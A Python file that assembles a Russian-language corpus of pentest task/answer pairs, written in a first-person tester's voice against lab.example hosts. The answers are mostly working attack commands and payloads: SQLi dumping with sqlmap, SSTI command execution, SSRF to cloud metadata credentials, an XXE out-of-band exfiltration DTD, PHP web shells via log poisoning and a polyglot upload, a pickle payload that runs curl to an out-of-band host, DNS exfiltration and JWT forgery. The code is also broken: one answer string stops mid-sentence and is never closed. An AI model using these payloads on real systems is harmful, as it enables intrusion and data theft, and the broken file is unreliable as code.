#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""Corpus part 1: web injection, authz, and modern web attack classes.

Each entry is a real operating pattern: what I ask myself, which command I run,
what a true/false positive looks like, and how I close it out.
Targets are lab hosts; outputs are representative, never invented findings.
"""

P1 = []


def add(task, answer):
    P1.append({"task": task, "answer": answer})


# ---------------------------------------------------------------- SQLi
add(
    "Проверь параметр id на SQL-инъекцию: https://lab.example/item?id=1",
    """Начинаю с определения типа параметра и базовой реакции.

```bash
curl -s "https://lab.example/item?id=1" -o b1.html -w '%{http_code} %{size_download}\\n'
curl -s "https://lab.example/item?id=1'" -o b2.html -w '%{http_code} %{size_download}\\n'
curl -s "https://lab.example/item?id=1%20AND%201=1" -o b3.html -w '%{http_code} %{size_download}\\n'
curl -s "https://lab.example/item?id=1%20AND%201=2" -o b4.html -w '%{http_code} %{size_download}\\n'
sha256sum b*.html
```

Три исхода и что они значат:

1. Все четыре ответа идентичны по хешу — параметр не влияет на SQL или кэшируется. Проверяю кэш (`cf-cache-status`, `age`) и повторяю с `Cache-Control: no-cache`.
2. `1'` даёт 500, а `1 AND 1=1` / `1 AND 1=2` дают разные размеры — почти наверняка string-контекст с ошибкой. Дальше нужен точный комментарий: `-- -`, `#`, `/* */` для MySQL, `--` для PostgreSQL/MSSQL.
3. Ответы 200, но тела совпадают при `1=1` и `1=2` — сравнение бесполезно, это не boolean-based. Перехожу к time-based.

Time-based — самый надёжный способ доказать без ошибок в теле:

```bash
for i in 1 2 3; do
  curl -s -o /dev/null -w "mysql %{time_total}\\n" "https://lab.example/item?id=1%20AND%20SLEEP(5)"
  curl -s -o /dev/null -w "pgsql %{time_total}\\n" "https://lab.example/item?id=1%3BSELECT%20pg_sleep(5)"
  curl -s "https://lab.example/item?id=1" -o /dev/null -w 'base  %{time_total}\\n'
done
```

Задержка должна быть воспроизводимой и кратной вводу: 5 с даёт ~5 с, 10 с даёт ~10 с, baseline < 1 с. Одиночная задержка 5 с ничего не доказывает — это может быть сетевой джиттер или прогрев пула соединений. Три замера с разными значениями — доказательство.

Уточняю СУБД и версию через error-based, только если ошибки реально отдаются в теле:

```bash
curl -s "https://lab.example/item?id=1%20AND%20extractvalue(1,concat(0x7e,version()))" | grep -oE '~[0-9][^<]{0,20}'
```

`~8.0.36` в ответе — MySQL 8. Далее подтверждаю чтение данных, а не только версию:

```bash
curl -s "https://lab.example/item?id=1%20UNION%20SELECT%201,user(),database(),3" | grep -oE '[a-z_]+@[a-z0-9._-]+'
```

Закрываю как подтверждённое только когда есть: воспроизводимая задержка или прочитанная строка из БД, стабильно, дважды. Если ни того, ни другого — пишу «не подтверждено», с указанием, что проверил (boolean, error, time) и какие ответы получил.

В отчёт:

```
### SQL-инъекция в параметре id
**Актив:** https://lab.example/item
**Уязвимость:** SQL Injection, CWE-89
**PoC-запрос:**
curl -s -o /dev/null -w '%{time_total}' "https://lab.example/item?id=1%20AND%20SLEEP(5)"
**Ответ:**
5.04 / 5.02 / 5.07 при baseline 0.31 — задержка кратна вводу, трижды
**Влияние:** чтение произвольных данных из БД приложения; подтверждено выводом user() и database()
**CVSS 3.1:** AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:N = 9.1
**Рекомендация:** параметризованные запросы; убрать конкатенацию ввода в SQL; минимальные права учётной записи БД
```""",
)

add(
    "SQLi найден, нужен дамп. Как действовать аккуратно и не положить базу?",
    """Дамп — самая рискованная часть работы: `--dump` по умолчанию тянет всё и может уронить БД или упереться в WAF. Действую по возрастанию нагрузки.

Шаг 1. Определяю СУБД и права, без выборки данных:

```bash
sqlmap -u "https://lab.example/item?id=1" --batch --level=2 --risk=2 \\
  --technique=BEU --threads=2 --timeout=30 --retries=2 \\
  --answers="follow=Y" --output-dir=/root/engagements/lab/sqlmap
```

Шаг 2. Только имена схем и таблиц, лимитом:

```bash
sqlmap -u "https://lab.example/item?id=1" --batch --dbs --threads=1
sqlmap -u "https://lab.example/item?id=1" --batch -D appdb --tables
```

Шаг 3. Дамп конкретной таблицы с ограничением строк, а не всей базы:

```bash
sqlmap -u "https://lab.example/item?id=1" --batch -D appdb -T users \\
  --dump --where="id<100" --threads=1 --hex
```

`--hex` важен: бинарные и юникод-данные не ломают вывод. `--threads=1` на боевой системе — сознательное ограничение, параллельные подзапросы дают лишнюю нагрузку и растят шанс бана.

Шаг 4. Пароли не вывожу в открытом виде в отчёт. Хеши фиксирую как факт наличия, но в отчёте маскирую:

```
users: 421 строка, поля id, login, pass_hash, role
  admin  $2y$10$... (bcrypt, 60 симв.)  — маскировано
  роль admin присутствует у 3 учётных записей
```

Что считается доказательством влияния: прочитанная строка из реальной таблицы с осмысленными значениями. Что не считается: вывод `version()` и `user()` — это подтверждение инъекции, но не доступа к данным.

Если по пути приходит 403/406/429 — это WAF. Не увеличиваю `--level`, наоборот: снижаю темп (`--delay=2`), меняю кодировку (`--tamper=space2comment,between`), и если не помогает — фиксирую как ограничение и отдаю то, что уже доказано.

Отдельно: `--os-shell` и `--file-write` не запускаю без явного согласования. Это уже не чтение данных, а запись на сервер.""",
)

# ---------------------------------------------------------------- XSS
add(
    "Проверь отражённый XSS в параметре q: https://lab.example/search?q=test",
    """Сначала смотрю, куда именно попадает ввод: контекст определяет payload.

```bash
curl -s "https://lab.example/search?q=zzq1" -o base.html
curl -s "https://lab.example/search?q=zzq%22%3E%3Cb%3E1" -o probe.html
grep -o '.\\{0,60\\}zzq1.\\{0,60\\}' base.html | head -5
grep -o '.\\{0,60\\}zzq.\\{0,60\\}' probe.html | head -5
```

Разбираю три варианта контекста:

1. Между тегами: `<div>zzq1</div>` — нужен `<script>alert(1)</script>` или `<img src=x onerror=...>`.
2. В атрибуте в двойных кавычках: `value="zzq1"` — нужен разрыв атрибута: `" onmouseover="...` или `"><svg onload=...>`.
3. В JS-строке: `var q='zzq1'` — нужен выход из строки: `';alert(1)//`.

Проверяю, что не экранируется:

```bash
for p in '%3Cb%3E1' '%22%3E%3Cb%3E1' '%27%3E%3Cb%3E1' '%3Cscript%3Ealert(1)%3C/script%3E'; do
  printf '%-34s ' "$p"
  curl -s "https://lab.example/search?q=$p" | grep -cE '<b>1|<script>alert|onerror='
done
```

Если кавычка превращается в `&quot;`, а `<` в `&lt;` — отражение есть, исполнения нет. Это не XSS, это корректное экранирование, и в отчёт такое идёт как «не подтверждено» с указанием, что проверил все три контекста.

Если разрыв атрибута проходит — нужен sink с реальным обработчиком события, а не просто вставленный текст:

```bash
curl -s 'https://lab.example/search?q=zzq%22onmouseover%3Ddocument.body.dataset.pwned%3D1%20x%3D%22' -o expl.html
grep -c onmouseover base.html expl.html
grep -o 'value="zzq"[^>]\\{0,120\\}' expl.html | head -2
```

Ключевая проверка — сравнение: `0` в baseline и `>0` в exploit, при этом в exploit видно, что кавычка закрыла атрибут и `onmouseover` стал отдельным атрибутом. Это доказательство отражения в исполняемом контексте.

Исполнение подтверждаю в браузере, а не на словах. В headless Chrome через CDP отправляю доверенное событие мыши по элементу и читаю маркер:

```python
await page.send("Runtime.evaluate", {"expression": "document.body.dataset.pwned"})
# до клика: None ; после mouseMoved по элементу: "1"
```

Без доверенного события `onmouseover` не сработает, и это частая причина ложного «не сработало». `autofocus`/`onfocus` тоже ненадёжны: если на странице есть другие `autofocus`, фокус уходит к ним.

Если sink — hidden input без геометрии (0×0), кликнуть нельзя. Тогда ищу другой экземпляр того же параметра на странице, где элемент видим, либо фиксирую отражение без исполнения и честно пишу: «отражение подтверждено, исполнение требует взаимодействия пользователя».""",
)

add(
    "Отчёт по XSS: как правильно оформить, чтобы не завысить критичность",
    """Ключевое различие, которое я держу в голове: отражение ≠ исполнение ≠ влияние.

Три уровня доказанности:

- **Отражение**: payload виден в ответе сервера в исполняемом контексте (разрыв атрибута, выход из JS-строки). Это уже уязвимость, но ещё не доказанное исполнение.
- **Исполнение**: обработчик реально сработал в браузере — зафиксирован маркер (`dataset.pwned`, вызов функции, сетевое событие).
- **Влияние**: что атакующий получает. Чтение cookie возможно только если они не `HttpOnly`. Кража сессии — только если сессия в cookie. Действия от имени жертвы — если есть CSRF-токены, которые скрипт может прочитать.

Отсюда калибровка CVSS. Reflected XSS с обязательным кликом по ссылке и сессией в `HttpOnly` cookie — это `AV:N/AC:L/PR:N/UI:R/S:C/C:L/I:L/A:N = 6.1`. Тот же XSS, но сессия в читаемой cookie и подтверждён захват — `C:H/I:H` и уже 8.8+. Stored XSS без взаимодействия — `UI:N`, что поднимает вектор.

Что я всегда проверяю перед тем, как поставить `C:H`:

```bash
curl -sI "https://lab.example/" | grep -i 'set-cookie'
# HttpOnly вижу -> чтение cookie через document.cookie невозможно
```

И проверяю фактически:

```python
# в браузере на уязвимой странице
"document.cookie"   # пусто при HttpOnly
```

Если `document.cookie` пуст, я не пишу «кража сессии». Пишу «выполнение произвольного JS в контексте жертвы», а влияние — по факту: фишинг внутри домена, подмена контента, действия через same-origin запросы.

Шаблон, который я использую:

```
### Reflected XSS в параметре q
**Актив:** https://lab.example/search
**Уязвимость:** Reflected Cross-Site Scripting, CWE-79
**PoC-запрос:**
GET /search?q=zzq%22onmouseover%3Ddocument.body.dataset.pwned%3D1%20x%3D%22
**Ответ:**
HTTP 200, baseline 218 784 Б / 0 вхождений onmouseover;
exploit 219 294 Б / 9 вхождений; sink:
value="zzq"onmouseover=document.body.dataset.pwned=1 x="">
Исполнение: CDP mouseMoved, document.body.dataset.pwned === "1"
**Влияние:** выполнение JS в origin жертвы при переходе по ссылке.
document.cookie пуст (HttpOnly) — кража сессии не подтверждена.
**CVSS 3.1:** AV:N/AC:L/PR:N/UI:R/S:C/C:L/I:L/A:N = 6.1
**Рекомендация:** контекстное экранирование (HTML-attribute encoding), CSP с nonce, HttpOnly+Secure+SameSite для cookie
```

Правило, которое не нарушаю: если влияние не проверено — оно так и написано. Оценка строится на доказанном, а не на «а могло бы быть».""",
)

# ---------------------------------------------------------------- SSTI
add(
    "Проверь шаблонный движок на SSTI в параметре name: https://lab.example/hello?name=world",
    """SSTI ищу математикой, а не списком payload'ов: это самый чистый индикатор вычисления на сервере.

```bash
for p in '{{7*7}}' '${7*7}' '<%= 7*7 %>' '#{7*7}' '{{7*"7"}}'; do
  printf '%-16s ' "$p"
  curl -s -G "https://lab.example/hello" --data-urlencode "name=$p" | grep -oE '\\b49\\b|7777777|777777777777777777' | head -1
done
```

`49` в ответе — шаблон вычислен. Дальше определяю движок по поведению, а не по догадке:

- `{{7*7}}` → 49, `{{7*'7'}}` → 7777777 — Twig (PHP).
- `{{7*7}}` → 49, `{{7*'7'}}` → 49 — Jinja2 (Python).
- `${7*7}` → 49 — EL/Freemarker/Thymeleaf.
- `<%= 7*7 %>` → 49 — ERB/EJS.

Дальше — подтверждение чтения контекста, для Jinja2:

```bash
curl -s -G "https://lab.example/hello" --data-urlencode "name={{7*7}}{{config.__class__.__init__.__globals__['os'].popen('id').read()}}"
```

Вижу `uid=33(www-data)` — это уже RCE, а не «возможный SSTI». Никогда не заявляю RCE по одному `{{7*7}}`: вычисление арифметики доказывает шаблон, но не доступ к объектам. Нужен второй шаг — чтение переменной окружения или выполнение команды.

Песочницы: многие движки режут `__class__`, `__globals__`, `popen`. Тогда проверяю альтернативы и фиксирую глубину:

```bash
# Jinja2 без dunder-доступа
{{ lipsum.__globals__["os"].popen("id").read() }}
{{ cycler.__init__.__globals__.os.popen("id").read() }}
# Twig
{{_self.env.registerUndefinedFilterCallback("exec")}}{{_self.env.getFilter("id")}}
```

Если все варианты отдают 500 или пустоту, а `{{7*7}}` работает — это SSTI с ограниченным доступом. В отчёт: «вычисление выражений подтверждено, выполнение команд заблокировано песочницей», CVSS по факту (обычно `C:L/I:L`), а не 9.8.

Влияние по факту: `id` → `www-data` в контейнере — это процесс приложения, не хост. Не пишу «компрометация сервера», пишу «выполнение команд от пользователя веб-приложения».""",
)

# ---------------------------------------------------------------- SSRF
add(
    "Проверь SSRF в параметре url: https://lab.example/fetch?url=https://example.com",
    """Первый шаг — понять, говорим ли мы с сервером или с моим клиентом. Это отсекает половину ложных находок.

```bash
# уникальный хост, который вижу только я
curl -s "https://lab.example/fetch?url=https://$(date +%s).oob.example.net/ping"
# смотрю приход в interactsh-client
```

Приход DNS/HTTP на OOB-домен — сервер реально делает запрос. Без этого любой «SSRF» может быть редиректом на стороне клиента или просто 200 от прокси.

Дальше — что доступно изнутри:

```bash
curl -s "https://lab.example/fetch?url=http://127.0.0.1:80/" -w '\\n%{http_code}\\n'
curl -s "https://lab.example/fetch?url=http://169.254.169.254/latest/meta-data/" | head -20
curl -s "https://lab.example/fetch?url=file:///etc/passwd" | head -5
curl -s "https://lab.example/fetch?url=gopher://127.0.0.1:6379/_INFO" | head -5
```

Каждый протокол — отдельная проверка. `file://` работает в Python/Java-клиентах, `gopher://` даёт доступ к Redis/MySQL, `dict://` к сервисам. Если все четыре отдают 400/403 — фильтр есть, и это уже не «SSRF», а «попытка SSRF заблокирована».

Обход фильтров, когда есть blacklist на `127.0.0.1`:

```
http://127.1/            http://0.0.0.0/
http://[::1]/            http://0177.0.0.1/       (восьмеричный)
http://2130706433/       (десятичный)
http://127.0.0.1.nip.io/ (DNS rebinding)
http://localtest.me/
```

И DNS rebinding для случая, когда резолв проверяют один раз, а запрос делают второй:

```bash
# домен, который сначала отдаёт публичный IP, потом 127.0.0.1
curl -s "https://lab.example/fetch?url=http://<rebind-host>/"
```

Облачные метаданные — самое ценное. AWS IMDSv1: `http://169.254.169.254/latest/meta-data/iam/security-credentials/` отдаёт имя роли, затем ключи. GCP требует заголовок `Metadata-Flavor: Google`, что часто ломает эксплойт — проверяю, можно ли задать заголовки через параметр.

Калибровка: SSRF с доступом к метаданным и полученными временными ключами — это `C:H/I:H`, часто `S:C` (выход за границу приложения в облако) и 9+. SSRF только с доступом к localhost-порту без данных — `C:L/I:N` и 5–6. Разница в доказанном доступе, а не в слове «SSRF».""",
)

# ---------------------------------------------------------------- XXE
add(
    "Проверь XML-эндпоинт на XXE: POST https://lab.example/api/import",
    """XXE требует, чтобы XML реально парсился с внешними сущностями. Проверяю в три шага.

```bash
cat > /tmp/xxe1.xml <<'XML'
<?xml version="1.0" encoding="UTF-8"?>
<root><name>test</name></root>
XML
curl -s -X POST https://lab.example/api/import -H 'Content-Type: application/xml' --data-binary @/tmp/xxe1.xml -w '\\n%{http_code}\\n'
```

Если базовый XML не принимается — эндпоинт не XML или требует подписи. Тогда XXE тут нет, и я не выдумываю.

Если принимается, проверяю file disclosure:

```bash
cat > /tmp/xxe2.xml <<'XML'
<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE r [<!ENTITY x SYSTEM "file:///etc/passwd">]>
<root><name>&x;</name></root>
XML
curl -s -X POST https://lab.example/api/import -H 'Content-Type: application/xml' --data-binary @/tmp/xxe2.xml | grep -E 'root:x|daemon:x'
```

`root:x:0:0` в ответе — чтение файла подтверждено. Если пусто, но ответ 200 — смотрю, не съел ли парсер DTD (часто `DOCTYPE` вырезают regex'ом).

OOB — когда данные не возвращаются в ответе:

```bash
cat > /tmp/xxe3.xml <<'XML'
<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE r [<!ENTITY % p SYSTEM "http://<oob>/dtd.dtd"> %p;]>
<root><name>1</name></root>
XML
# dtd.dtd: <!ENTITY % f SYSTEM "file:///etc/passwd"><!ENTITY &#x25; exfil "<!ENTITY send SYSTEM 'http://<oob>/?d=%f;'>">
```

Приход запроса на OOB с содержимым файла — доказательство. Приход только первого запроса за DTD — доказательство, что внешние сущности разрешены, но без чтения данных. Это разные уровни, их нельзя смешивать.

Чтение через ошибку, когда ответ не содержит данных:

```
<!ENTITY x SYSTEM "php://filter/convert.base64-encode/resource=/etc/passwd">
```

Base64 в тексте ошибки парсера — тоже подтверждение.

Частая ловушка: `Content-Type: application/xml` не принимается, но `text/xml` или `application/soap+xml` проходят. Проверяю оба, прежде чем говорить «XXE нет».

Влияние: чтение локальных файлов — `C:H`. Если удаётся `expect://` или PHP-обёртка на запись — добавляется `I:H`. SSRF через `SYSTEM "http://169.254.169.254/..."` — отдельный вектор, проверяю отдельно.""",
)

# ---------------------------------------------------------------- LFI / traversal
add(
    "Проверь LFI в параметре page: https://lab.example/index.php?page=home",
    """Начинаю с базовой деградации: что происходит при несуществующем файле и при выходе из каталога.

```bash
curl -s "https://lab.example/index.php?page=zznotexist" -w '\\n%{http_code} %{size_download}\\n' -o n1.html
curl -s "https://lab.example/index.php?page=home" -w '\\n%{http_code} %{size_download}\\n' -o n2.html
```

Разные размеры и текст ошибки вроде `Warning: include(): Failed opening` — файл подставляется в путь. Тогда проверяю traversal:

```bash
for p in '../../../../etc/passwd' '....//....//....//etc/passwd' '..%2f..%2f..%2f..%2fetc%2fpasswd' '/etc/passwd' 'php://filter/convert.base64-encode/resource=index.php'; do
  printf '%-58s ' "$p"
  curl -s -G "https://lab.example/index.php" --data-urlencode "page=$p" | grep -cE 'root:x:0:0|PD9waHA'
done
```

Три уровня результата:

- `root:x:0:0` — LFI с чтением файлов, подтверждено.
- Base64 от `index.php` — тоже LFI, но через filter-обёртку; полезно, когда прямой вывод режется.
- Ничего, 500 или пустой include — фильтр. Тогда смотрю обходы: двойное кодирование `%252e%252e%252f`, юникод `%c0%ae`, добавление суффикса `.php` (тогда нужен null-byte в старых PHP или обход через `php://filter`).

Log poisoning как escalation, когда нет прямого чтения, но есть запись в лог:

```bash
curl -s "https://lab.example/" -A '<?php system($_GET["c"]); ?>'
curl -s "https://lab.example/index.php?page=/var/log/apache2/access.log&c=id" | grep -oE 'uid=[0-9]+'
```

Это уже RCE. Я делаю это только если есть разрешение на эксплуатацию: запись в лог — изменение состояния системы.

`/proc/self/environ`, `/proc/self/cmdline`, `/root/.ssh/id_rsa`, `/var/www/.env` — стандартный порядок, когда `/etc/passwd` читается, но дальше интереснее. Начинаю с `.env`: там ключи БД, и это прямое влияние, а не просто чтение системного файла.

Разница в отчёте: чтение `/etc/passwd` — `C:H`, но реального секрета нет. Чтение `.env` с паролем БД и подтверждённым входом в БД — `C:H` плюс `I:H`, и это уже цепочка ("",
)

# ---------------------------------------------------------------- command injection
add(
    "Проверь инъекцию команд в параметре host: https://lab.example/ping?host=127.0.0.1",
    """Инъекция команд доказывается временем или OOB, а не эхом в ответе — эхо часто фильтруется.

```bash
# baseline
curl -s "https://lab.example/ping?host=127.0.0.1" -o /dev/null -w 'base %{time_total}\\n'
# разделители
for s in '%3B' '%7C' '%26%26' '%0A' '%60'; do
  printf '%-6s ' "$s"
  curl -s -o /dev/null -w '%{time_total}\\n' "https://lab.example/ping?host=127.0.0.1${s}sleep%205"
done
```

Сработал разделитель — время ~5 с против baseline < 1 с. Повторяю три раза и с разными значениями (3, 5, 8), чтобы исключить джиттер:

```bash
for n in 3 5 8; do
  curl -s -o /dev/null -w "sleep$n %{time_total}\\n" "https://lab.example/ping?host=127.0.0.1%3Bsleep%20$n"
done
```

OOB как второй, независимый способ:

```bash
curl -s "https://lab.example/ping?host=127.0.0.1%3Bcurl%20http://<oob>/cmd"
```

Приход на OOB — сервер выполняет команды. Это сильнее, чем задержка, потому что показывает сетевую достижимость.

Слепые варианты, когда ни эха, ни времени нет: запись в файл и чтение через тот же LFI, либо DNS-exfil посимвольно (`nslookup $(whoami).<oob>`).

Аргументная инъекция отличается от shell-инъекции: если приложение вызывает `ping` без shell, `;` не сработает, но сработает подстановка опций:

```bash
curl -s "https://lab.example/ping?host=-c1%20127.0.0.1"
curl -s "https://lab.example/ping?host=127.0.0.1%20-oG%20/tmp/x"
```

Это тоже injection, только другого класса (CWE-88), и лечится иначе — валидацией аргументов, а не экранированием shell.

Влияние: выполнение от `www-data` — это не root. Пишу точно: «выполнение команд ОС от пользователя веб-сервера». Проверяю, что доступно: чтение `.env`, запись в webroot, доступ к внутренней сети. Каждое — отдельным шагом и с доказательством.""",
)

# ---------------------------------------------------------------- deserialization
add(
    "Проверь небезопасную десериализацию: cookie session содержит base64 PHP-сериализацию",
    """Признак, который я ищу: base64, декодирующийся в строку вида `a:2:{s:4:"user";s:5:"admin";...}`.

```bash
echo 'Tzoy...' | base64 -d | head -c 300
# a:2:{s:4:"user";s:5:"guest";s:4:"role";s:4:"user";}
```

Если это PHP `serialize()`, проверяю, есть ли объекты, а не только массивы. Массив безопасен, объект — точка входа для POP-chain.

```bash
echo '<cookie>' | base64 -d | grep -c 'O:[0-9]*:"'
```

`O:...` в выводе — есть объекты. Дальше нужен gadget из подключённых библиотек. Без знания кода это гадание, поэтому действую так:

1. Подменяю типы и смотрю на реакцию: `s:4:"role";s:5:"admin"` вместо `user`. Если привилегии меняются — это type juggling/IDOR через cookie, уже влияние.
2. Проверяю, отражается ли объект в ошибке: подставляю `O:8:"stdClass":1:{s:1:"a";s:1:"b";}`. Если ответ 500 с трейсом — десериализация объектов включена.
3. Ищу известные gadget-chain по версии фреймворка (`composer.lock`, `X-Powered-By`).

Для Java — маркер `rO0AB` в base64, для Python pickle — `gASV` или `\x80\x04`. Python pickle всегда RCE, если проходит: собираю полезную нагрузку и проверяю OOB.

```bash
python3 -c "
import pickle,os,base64
class E:
    def __reduce__(self): return (os.system,('curl http://<oob>/pickle',))
print(base64.b64encode(pickle.dumps(E())).decode())
"
```

Ключевая дисциплина: не отправляю POP-chain, который может уронить приложение, без согласования. Сначала — безопасный маркер (`stdClass`, безвредный объект), потом RCE.

Калибровка: подтверждённая десериализация объектов без RCE — `C:L/I:L` (5–6). RCE через цепочку — 9+. Разница огромная, и её нельзя размывать.""",
)

# ---------------------------------------------------------------- file upload
add(
    "Проверь загрузку файлов: POST https://lab.example/upload (поле file)",
    """Проверяю по слоям, от самого безопасного теста к самому рискованному.

Слой 1. Принимается ли расширение:

```bash
for e in txt php phtml php5 jsp aspx; do
  printf 'x' > /tmp/t.$e
  printf '%-6s ' "$e"
  curl -s -X POST https://lab.example/upload -F "file=@/tmp/t.$e" -w '%{http_code}\\n' -o /tmp/r.$e
done
```

Слой 2. Проверяется ли содержимое (magic bytes), а не расширение:

```bash
printf '<?php echo 1; ?>' > /tmp/x.jpg
curl -s -X POST https://lab.example/upload -F "file=@/tmp/x.jpg;type=image/jpeg" -w '%{http_code}\\n'
```

Слой 3. Где оказывается файл и отдаётся ли он как исполняемый:

```bash
curl -s -X POST https://lab.example/upload -F "file=@/tmp/x.php" | grep -oE '"/uploads/[^"]+"'
curl -s "https://lab.example/uploads/x.php" -w '\\n%{http_code}\\n'
```

`200` и выполненный код — RCE. `200`, но файл отдан как текст/скачивание — загрузка есть, исполнения нет. `403` — каталог закрыт.

Обходы, когда фильтр по расширению: `.phtml`, `.php5`, `.php.jpg`, `.php%00.jpg`, двойное расширение, регистр `.PHP`. Когда фильтр по `Content-Type`: подмена заголовка. Когда проверка magic bytes: добавляю GIF-заголовок `GIF89a;` перед PHP-кодом.

```bash
printf 'GIF89a;<?php system($_GET["c"]); ?>' > /tmp/poly.gif
```

`.htaccess` как escalation, если загрузка произвольного имени разрешена:

```
AddType application/x-httpd-php .gif
```

После загрузки такого `.htaccess` все `.gif` начинают исполняться. Это классика, но и самая заметная — меняет поведение сервера, поэтому только с согласованием.

Отчёт: «загрузка PHP-файла с последующим исполнением» — `I:H/C:H` и 9+. «Загрузка произвольного файла без исполнения» — это `I:L`, 5–6, и часто даже не уязвимость, если каталог изолирован и отдаётся как статика.""",
)

# ---------------------------------------------------------------- JWT
add(
    "Проверь JWT: cookie auth содержит eyJhbGciOiJIUzI1NiJ9...",
    """Первое — прочитать заголовок и полезную нагрузку, не ломая подпись:

```bash
T='eyJhbGciOiJIUzI1NiJ9.eyJ1c2VyIjoiZ3Vlc3QiLCJyb2xlIjoidXNlciJ9.sig'
echo "$T" | cut -d. -f1 | base64 -d 2>/dev/null; echo
echo "$T" | cut -d. -f2 | base64 -d 2>/dev/null; echo
```

Вижу `{"alg":"HS256"}` и `{"user":"guest","role":"user"}`. Дальше четыре проверки по порядку.

1. None algorithm:

```bash
H=$(printf '{"alg":"none","typ":"JWT"}' | base64 -w0 | tr '+/' '-_' | tr -d '=')
P=$(printf '{"user":"admin","role":"admin"}' | base64 -w0 | tr '+/' '-_' | tr -d '=')
curl -s -H "Cookie: auth=$H.$P." https://lab.example/admin -w '\\n%{http_code}\\n'
```

`200` и админка — критично. Если 401 — сервер проверяет alg, это правильно.

2. Weak secret:

```bash
echo "$T" > /tmp/jwt.txt
hashcat -m 16500 /tmp/jwt.txt /usr/share/seclists/Passwords/Common-Credentials/10k-most-common.txt --quiet
```

Подобранный секрет — полный контроль над токенами. Проверяю подпись своим ключом и захожу.

3. kid injection / path traversal:

```bash
# kid указывает на файл, который я контролирую
{"alg":"HS256","kid":"../../dev/null"}
# секрет = пустая строка
```

4. JKU/X5U подмена ключа, если в заголовке есть `jku` или `x5u` — указываю свой URL с JWKS и подписываю своим ключом. Проверяю, ходит ли сервер за ключом по внешнему адресу (OOB).

Калибровка: alg=none или подобранный секрет с доступом в админку — 9+. Просто «слабый секрет, но подпись всё равно проверяется и роль берётся из БД» — это `C:L`, потому что подделка токена не даёт эскалации.

Важно: не путать «токен принят» с «токен дал права». Проверяю доступ к ресурсу, который был закрыт для гостя, и сравниваю с baseline под гостем. Только разница в доступе — доказательство.""",
)

# ---------------------------------------------------------------- IDOR / authz
add(
    "Проверь IDOR: GET /api/invoice/1001 возвращает счёт; есть второй аккаунт",
    """Правильный тест IDOR — это сравнение двух аккаунтов на одном и том же объекте, а не просто «подставил число и увидел данные».

```bash
# аккаунт A (владелец 1001)
curl -s -H "Authorization: Bearer $A" https://lab.example/api/invoice/1001 -o a1001.json -w 'A/1001 %{http_code}\\n'
# аккаунт B (владелец 2001) запрашивает чужой объект
curl -s -H "Authorization: Bearer $B" https://lab.example/api/invoice/1001 -o b1001.json -w 'B/1001 %{http_code}\\n'
# контроль: B запрашивает свой объект
curl -s -H "Authorization: Bearer $B" https://lab.example/api/invoice/2001 -o b2001.json -w 'B/2001 %{http_code}\\n'
```

Четыре возможных исхода:

- B/1001 → 200 с данными, B/2001 → 200 со своими данными. Это IDOR: B читает чужой счёт.
- B/1001 → 403, B/2001 → 200. Контроль доступа работает, IDOR нет.
- B/1001 → 404, B/2001 → 200. Тоже защита (объект скрыт). Не IDOR.
- B/1001 → 200 и B/2001 → 200 с **одинаковым** телом. Значит параметр игнорируется и отдаётся объект по умолчанию. Это не IDOR, а другая ошибка; проверяю, чей объект отдаётся.

Ключевой момент: если мой и чужой запросы оба получают 403 — это не доказательство защиты, а отсутствие доступа. Тогда нужен аккаунт с правами на объект, иначе тест невалиден.

UUID не защищает от IDOR, если UUID чужой утекает в списках:

```bash
curl -s -H "Authorization: Bearer $B" https://lab.example/api/invoices | grep -oE '"id":"[0-9a-f-]{36}"' | head -3
# подставляю чужой UUID
```

Запись важнее чтения:

```bash
curl -s -X PATCH -H "Authorization: Bearer $B" -H 'Content-Type: application/json' \\
  -d '{"amount":1}' https://lab.example/api/invoice/1001 -w '\\n%{http_code}\\n'
```

Если сумма чужого счёта изменилась — `I:H`, это уже влияние на бизнес-данные.

В отчёт всегда вставляю обе стороны: запрос A (владелец) и запрос B (чужак), иначе находку невозможно проверить.""",
)

add(
    "Массовое присвоение (mass assignment): PUT /api/user/me с полем role",
    """Проверяю, принимает ли сервер поля, которые не должен.

```bash
# baseline: моя роль
curl -s -H "Authorization: Bearer $T" https://lab.example/api/user/me | tee me1.json
# попытка поднять роль
curl -s -X PUT -H "Authorization: Bearer $T" -H 'Content-Type: application/json' \\
  -d '{"name":"test","role":"admin"}' https://lab.example/api/user/me -w '\\n%{http_code}\\n'
# перечитываю
curl -s -H "Authorization: Bearer $T" https://lab.example/api/user/me | tee me2.json
diff <(python3 -m json.tool me1.json) <(python3 -m json.tool me2.json)
```

Роль изменилась — mass assignment подтверждён. Не изменилась, но 200 — поле проигнорировано (безопасно). 403 — есть allowlist (безопасно).

Пробую варианты, которые часто утекают: `is_admin`, `role`, `roles[]`, `permissions`, `verified`, `balance`, `owner_id`, `tenant_id`. Особенно `tenant_id` — межтенантный доступ страшнее, чем админ в своём тенанте.

Обход allowlist через вложенность или другой Content-Type:

```bash
-d '{"profile":{"role":"admin"}}'
-H 'Content-Type: application/x-www-form-urlencoded' -d 'role=admin'
```

GraphQL-вариант: mutation с лишним полем в input.

Доказательство: до и после, с указанием, что роль изменилась и дала доступ к ресурсу, закрытому ранее. Без второго шага это «поле принято», а не «привилегии повышены».""",
)

# ---------------------------------------------------------------- CSRF / CORS
add(
    "Проверь CSRF на смену email: POST /settings/email",
    """CSRF — это про отсутствие привязки запроса к пользователю, а не про отсутствие токена в форме.

Проверяю три вещи по порядку.

1. Есть ли CSRF-токен и проверяется ли он:

```bash
curl -s -c /tmp/cj -b /tmp/cj https://lab.example/settings -o s.html
grep -oE 'name="(_token|csrf[^"]*)" value="[^"]+"' s.html | head -3
# отправляю без токена
curl -s -b /tmp/cj -X POST https://lab.example/settings/email \\
  -d 'email=attacker@example.net' -w '\\n%{http_code}\\n'
# отправляю с неверным токеном
curl -s -b /tmp/cj -X POST https://lab.example/settings/email \\
  -d 'email=attacker@example.net&_token=wrong' -w '\\n%{http_code}\\n'
```

Без токена 200 и письмо сменилось — CSRF есть. 403 — защита работает.

2. SameSite у cookie сессии:

```bash
curl -sI https://lab.example/login | grep -i 'set-cookie'
# SameSite=Lax  -> cross-site POST не отправит cookie, CSRF практически закрыт
# Set-Cookie без SameSite -> в Chrome по умолчанию Lax, но в старых клиентах нет
```

3. Content-Type: если эндпоинт принимает `text/plain` или `application/x-www-form-urlencoded` без preflight, HTML-форма сможет отправить запрос. Если требует `application/json` и проверяет `Origin` — CSRF фактически закрыт CORS-политикой.

